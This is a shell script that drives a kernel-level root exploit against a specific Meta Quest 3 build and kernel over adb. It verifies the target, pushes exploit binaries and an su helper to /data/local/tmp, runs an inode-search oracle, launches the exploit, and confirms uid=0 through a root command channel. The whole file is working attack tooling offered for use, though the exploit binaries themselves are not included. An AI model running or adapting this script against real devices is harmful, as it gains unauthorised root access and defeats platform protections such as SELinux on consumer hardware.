#!/bin/sh
set -eu

HERE=$(CDPATH= cd -- "$(dirname -- "$0")/.." && pwd)
SERIAL=${1:-${ANDROID_SERIAL:-}}

adb_run() {
    if [ -n "$SERIAL" ]; then
        adb -s "$SERIAL" "$@"
    else
        adb "$@"
    fi
}

if [ -z "$SERIAL" ]; then
    ND=$(adb devices 2>/dev/null | awk 'NR > 1 && $2 == "device" { c++ } END { print c + 0 }')
    if [ "$ND" -gt 1 ]; then
        echo "[-] multiple adb devices; pass one serial as the first argument" >&2
        exit 1
    fi
fi

for f in rsrc_exploit iowq_oracle rootpayload su; do
    if [ ! -x "$HERE/bin/$f" ]; then
        echo "missing bin/$f; run scripts/build.sh first" >&2
        exit 1
    fi
done

ID_OUT=$(adb_run shell 'id' 2>/dev/null | tr -d '\r' || true)
case "$ID_OUT" in
    *uid=0\(*) echo "[-] already root; exegol is not needed" >&2; exit 1 ;;
esac

BUILD=$(adb_run shell 'getprop ro.build.version.incremental' 2>/dev/null | tr -d '\r' || true)
KERNEL=$(adb_run shell 'uname -r' 2>/dev/null | tr -d '\r' || true)
MODEL=$(adb_run shell 'getprop ro.product.model' 2>/dev/null | tr -d '\r' || true)
DEVICE=$(adb_run shell 'getprop ro.product.device' 2>/dev/null | tr -d '\r' || true)

if [ "$MODEL" != "Quest 3" ] || [ "$DEVICE" != "eureka" ]; then
    echo "[-] wrong device: model=$MODEL device=$DEVICE" >&2
    exit 1
fi
if [ "$BUILD" != "53145330047400520" ]; then
    echo "[-] wrong build: $BUILD" >&2
    exit 1
fi
if [ "$KERNEL" != "5.10.252-g7372e2d97607" ]; then
    echo "[-] wrong kernel: $KERNEL" >&2
    exit 1
fi

echo "[*] Pushing binaries"
adb_run push "$HERE/bin/rsrc_exploit" /data/local/tmp/rsrc_exploit >/dev/null
adb_run push "$HERE/bin/iowq_oracle" /data/local/tmp/iowq_oracle >/dev/null
adb_run push "$HERE/bin/rootpayload" /data/local/tmp/rootpayload >/dev/null
adb_run push "$HERE/bin/su" /data/local/tmp/su >/dev/null

echo "[*] Preparing bucket files"
adb_run shell '
    cd /data/local/tmp
    chmod 755 rsrc_exploit iowq_oracle rootpayload su
    mkdir -p iowq_files
    touch iowq_lease iowq_lease.2
    for i in $(seq 0 1023); do
        f=$(printf "iowq_files/f%04d" "$i")
        [ -s "$f" ] || dd if=/dev/zero of="$f" bs=4096 count=1 2>/dev/null
    done
' >/dev/null

echo "[*] Searching for a bucket-0 inode"
OUT=$(adb_run shell 'cd /data/local/tmp && timeout 60 ./iowq_oracle iowq_files/f iowq_lease 1024 2>&1' || true)
BUCKET=$(printf '%s\n' "$OUT" | sed -n 's/^FOUND //p' | tail -n 1)
if [ -z "$BUCKET" ]; then
    echo "[-] bucket-0 search failed" >&2
    printf '%s\n' "$OUT" | tail -n 20 >&2
    exit 1
fi
echo "[+] bucket-0 file: $BUCKET"

echo "[*] Launching exploit (this takes 20-60s)"
adb_run shell 'rm -f /data/local/tmp/q3rootproof /data/local/tmp/q3root.sh /data/local/tmp/q3root.out /data/local/tmp/q3root.run /data/local/tmp/exegol.log' >/dev/null
adb_run shell "cd /data/local/tmp && setsid ./rsrc_exploit '$BUCKET' /data/local/tmp/iowq_lease 1 > /data/local/tmp/exegol.log 2>&1 < /dev/null & echo started" >/dev/null

i=0
OK=0
while [ "$i" -lt 100 ]; do
    sleep 1
    PROOF=$(adb_run shell 'cat /data/local/tmp/q3rootproof 2>/dev/null' 2>/dev/null || true)
    case "$PROOF" in
        *uid=0*) OK=1; break ;;
    esac
    i=$((i + 1))
done

if [ "$OK" -ne 1 ]; then
    echo "[-] root did not appear; exploit log:" >&2
    adb_run shell 'tail -n 40 /data/local/tmp/exegol.log 2>/dev/null' >&2 || true
    exit 1
fi

echo "[+] root proof:"
printf '%s\n' "$PROOF"
echo "[+] testing root command channel"
printf 'id; cat /sys/fs/selinux/enforce\n' | adb_run shell /data/local/tmp/su

echo "[+] root is active. Keep the rsrc_exploit process alive until you finish."
echo "    Example: printf 'id\\n' | adb shell /data/local/tmp/su"
